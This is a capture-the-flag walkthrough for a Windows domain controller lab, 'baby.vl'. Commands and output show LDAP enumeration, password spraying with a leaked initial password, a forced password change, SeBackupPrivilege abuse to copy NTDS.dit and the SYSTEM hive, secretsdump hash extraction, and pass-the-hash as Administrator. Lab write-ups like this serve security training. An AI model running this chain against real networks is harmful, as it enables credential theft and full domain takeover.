### Attack chain

<img src="/budahacksecurity/uploads/md_images/baby/baby2.png" style="max-width:100%; border-radius:8px;">

Windows machine, easy difficulty:

1. LDAP service enumeration
2. Password in the user description
3. Password spraying
4. Password change
5. SeBackup privilege
6. Reading NTDS.dit
7. Hash dumping

### 1. Enumeration

##### 1.1 Port enumeration
We start with a port scan looking for attack vectors and surface.

```bash
# rustscan to scan the target's ports
rustscan -a $target  --ulimit 5000 -g > scan.txt

# store the output in the ports variable
ports=$(grep -oP '\[\K[^\]]+' scan.txt)
```

<img src="/budahacksecurity/uploads/md_images/baby/baby.png" style="max-width:100%; border-radius:8px;">

Once the open ports are identified, we run a more detailed scan to enumerate information about those ports:

```bash
sudo nmap -p$ports -sSVC -oN scan2.txt $target -vvv
```

We see that the domain name is **baby.vl** and the host name is **BABYDC**. Let's add it to our **/etc/hosts** file:

```bash
echo "<IP> baby.vl BABYDC.baby.vl" | sudo tee -a /etc/hosts
```

##### 1.2 SMB enumeration - 445/TCP

When trying to enumerate the SMB `shares` we fail to get access, neither with the guest user nor the anonymous user:

```bash
╭─󰣇 0xBDA  …/windows/easy/baby
╰─󰆍 ❯ nxc smb 10.129.234.71 -u '' -p '' --shares
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.234.71   445    BABYDC           [+] baby.vl\: 
SMB         10.129.234.71   445    BABYDC           [-] Error enumerating shares: STATUS_ACCESS_DENIED

╭─󰣇 0xBDA  …/windows/easy/baby
╰─󰆍 ❯ nxc smb 10.129.234.71 -u guest -p '' --shares
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\guest: STATUS_ACCOUNT_DISABLED 
```

##### 1.3 LDAP enumeration - 389/TCP

I started by enumerating the LDAP users and found that one user has their initial password written in the description:

```
 nxc ldap 10.129.234.71 -u '' -p '' --users                                                     
LDAP        10.129.234.71   389    BABYDC           [*] Windows Server 2022 Build 20348 (name:BABYDC) (domain:baby.vl) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.234.71   389    BABYDC           [+] baby.vl\: 
LDAP        10.129.234.71   389    BABYDC           [*] Enumerated 9 domain users: baby.vl
LDAP        10.129.234.71   389    BABYDC           -Username-                    -Last PW Set-       -BadPW-  -Description-                                               
LDAP        10.129.234.71   389    BABYDC           Guest                         <never>             0        Built-in account for guest access to the computer/domain    
LDAP        10.129.234.71   389    BABYDC           Jacqueline.Barnett            2021-11-21 10:11:03 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Ashley.Webb                   2021-11-21 10:11:03 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Hugh.George                   2021-11-21 10:11:03 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Leonard.Dyer                  2021-11-21 10:11:03 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Connor.Wilkinson              2021-11-21 10:11:08 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Joseph.Hughes                 2021-11-21 10:11:08 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Kerry.Wilson                  2021-11-21 10:11:08 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Teresa.Bell                   2021-11-21 10:14:37 0        Set initial password to BabyStart123!
```

Now that we have the users and a password, we are going to do **password spraying** to see if another user has the same password that **Teresa.Bell** had:

```
nxc ldap 10.129.234.71 -u '' -p '' --users | sed -n '6,13p' | awk '{print $5}' > user.txt
```

### 2. Exploitation

###### 2.1 Password spraying

```
nxc smb 10.129.234.71 -u user.txt -p 'BabyStart123!'  --continue-on-success
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Jacqueline.Barnett:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Ashley.Webb:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Hugh.George:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Leonard.Dyer:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Connor.Wilkinson:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Joseph.Hughes:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Kerry.Wilson:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Teresa.Bell:BabyStart123! STATUS_LOGON_FAILURE 
```

We see that no user has Teresa.Bell's password, so we keep enumerating the LDAP protocol. Now let's look at all the objects:

```
nxc ldap 10.129.234.71 -u '' -p '' --query "(objectClass=*)" ""  | grep "Response for object: "
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Administrator,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Guest,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=krbtgt,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Domain Computers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Domain Controllers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Schema Admins,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Enterprise Admins,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Cert Publishers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Domain Admins,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Domain Users,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Domain Guests,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Group Policy Creator Owners,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=RAS and IAS Servers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Allowed RODC Password Replication Group,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Denied RODC Password Replication Group,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Read-only Domain Controllers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Enterprise Read-only Domain Controllers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Cloneable Domain Controllers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Protected Users,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Key Admins,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Enterprise Key Admins,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=DnsAdmins,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=DnsUpdateProxy,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=dev,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Jacqueline Barnett,OU=dev,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Ashley Webb,OU=dev,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Hugh George,OU=dev,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Leonard Dyer,OU=dev,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Ian Walker,OU=dev,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=it,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Connor Wilkinson,OU=it,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Joseph Hughes,OU=it,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Kerry Wilson,OU=it,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Teresa Bell,OU=it,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Caroline Robinson,OU=it,DC=baby,DC=vl
```

We can see that we now have 2 more users that were not in the list. We try the password again:

```
╭─󰣇 0xBDA  …/windows/easy/baby
╰─󰆍 ❯ nxc smb 10.129.234.71 -u ian.walker -p 'BabyStart123!'              
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\ian.walker:BabyStart123! STATUS_LOGON_FAILURE 

╭─󰣇 0xBDA  …/windows/easy/baby
╰─󰆍 ❯ nxc smb 10.129.234.71 -u caroline.robinson -p 'BabyStart123!'  
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\caroline.robinson:BabyStart123! STATUS_PASSWORD_MUST_CHANGE 
```

##### 2.2 Password change

When trying to log in with ian and caroline we see that, for caroline, the password works but it must be changed (**STATUS_PASSWORD_MUST_CHANGE**):

```
nxc smb 10.129.234.71 -u caroline.robinson -p 'BabyStart123!' -M change-password -o NEWPASS=Password123
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\caroline.robinson:BabyStart123! STATUS_PASSWORD_MUST_CHANGE 
CHANGE-P... 10.129.234.71   445    BABYDC           [+] Successfully changed password for caroline.robinson
```

We change the password with the netexec **change-password** module. Another alternative would be to use the **changepasswd.py** tool:

```
changepasswd.py 'baby.vl/caroline.robinson:BabyStart123!'@$target -newpass 'Password123'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Changing the password of baby.vl\caroline.robinson
[*] Connecting to DCE/RPC as baby.vl\caroline.robinson
[!] Password is expired or must be changed, trying to bind with a null session.
[*] Connecting to DCE/RPC as null session
[*] Password was changed successfully.'
```

### 3. Post-exploitation

Now that we have the user and their password, let's log in via WinRM:

```
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

We see that caroline.robinson has the **SeBackupPrivilege** privilege, which lets us bypass read ACLs on any file, even those locked by the AD process.

##### 3.1 Create a diskshadow script

In the evil-winrm session:

```powershell
*Evil-WinRM* PS> echo "set context persistent nowriters" > diskshadow.dsh
*Evil-WinRM* PS> echo "add volume c: alias cvol" >> diskshadow.dsh
*Evil-WinRM* PS> echo "create" >> diskshadow.dsh
*Evil-WinRM* PS> echo "expose %cvol% z:" >> diskshadow.dsh
```

##### 3.2 Run diskshadow

```powershell
*Evil-WinRM* PS> diskshadow /s diskshadow.dsh
```

This mounts the snapshot as drive `Z:`.

##### 3.3 Copy NTDS.dit from the snapshot

```powershell
*Evil-WinRM* PS> robocopy /b Z:\Windows\NTDS . ntds.dit
```

The `/b` flag uses robocopy's "backup" mode, which invokes `SeBackupPrivilege` to bypass the file permissions.

##### 3.4 Extract the SYSTEM hive (needed to decrypt NTDS.dit)

```powershell
*Evil-WinRM* PS> reg save hklm\system C:\Users\Caroline.Robinson\Documents\system.bak
```

This does not need the snapshot because `reg save` with backup privileges can also read the in-use hive.

##### 3.5 Download both files to your machine

From the evil-winrm session:

```powershell
*Evil-WinRM* PS> download ntds.dit
*Evil-WinRM* PS> download system.bak
```

##### 3.6 Extract the hashes with secretsdump (Impacket)

Now on your attacker machine:

```bash
secretsdump.py -ntds ntds.dit -system system.bak LOCAL
```

This gives you **all the domain NTLM hashes**, including the `Administrator`'s. With that you can do a direct pass-the-hash without needing the cleartext password:

```bash
evil-winrm -i $target -u Administrator -H '<extracted_ntlm_hash>'
```
